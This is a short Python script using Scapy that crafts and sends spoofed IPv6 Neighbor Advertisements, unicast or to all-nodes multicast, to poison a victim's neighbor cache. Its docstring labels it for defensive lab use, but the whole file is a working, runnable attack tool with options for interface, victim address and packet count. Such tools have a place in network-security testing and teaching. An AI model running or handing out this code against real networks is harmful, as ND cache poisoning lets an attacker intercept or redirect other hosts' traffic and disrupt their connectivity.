#!/usr/bin/env python3
"""Spoofed IPv6 Neighbor Advertisement (ND cache poisoning). Defensive lab use only.
  na  : unicast spoofed NA to the victim (claims target_ip is-at our MAC, Override=1)
  gna : gratuitous NA to all-nodes multicast
"""
import argparse
from scapy.all import (Ether, IPv6, ICMPv6ND_NA, ICMPv6NDOptDstLLAddr,
                       get_if_hwaddr, sendp, conf)
conf.verb = 0

def build(iface, variant, target_ip, victim_ip, victim_mac):
    ll = get_if_hwaddr(iface)
    na = ICMPv6ND_NA(tgt=target_ip, R=0, S=0, O=1) / ICMPv6NDOptDstLLAddr(lladdr=ll)
    if variant == "na":
        return Ether(src=ll, dst=victim_mac) / IPv6(src=target_ip, dst=victim_ip) / na
    if variant == "gna":
        return Ether(src=ll, dst="33:33:00:00:00:01") / IPv6(src=target_ip, dst="ff02::1") / na
    raise SystemExit(f"unknown variant: {variant}")

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--iface", required=True)
    ap.add_argument("--variant", default="na")
    ap.add_argument("--target-ip", default="fd00::1")
    ap.add_argument("--victim-ip", default="fd00::2")
    ap.add_argument("--victim-mac", default="33:33:00:00:00:01")
    ap.add_argument("--count", type=int, default=5)
    a = ap.parse_args()
    pkt = build(a.iface, a.variant, a.target_ip, a.victim_ip, a.victim_mac)
    sendp(pkt, iface=a.iface, count=a.count, inter=0.1, verbose=0)
    print(f"sent NA {a.variant} tgt {a.target_ip} is-at {get_if_hwaddr(a.iface)}")
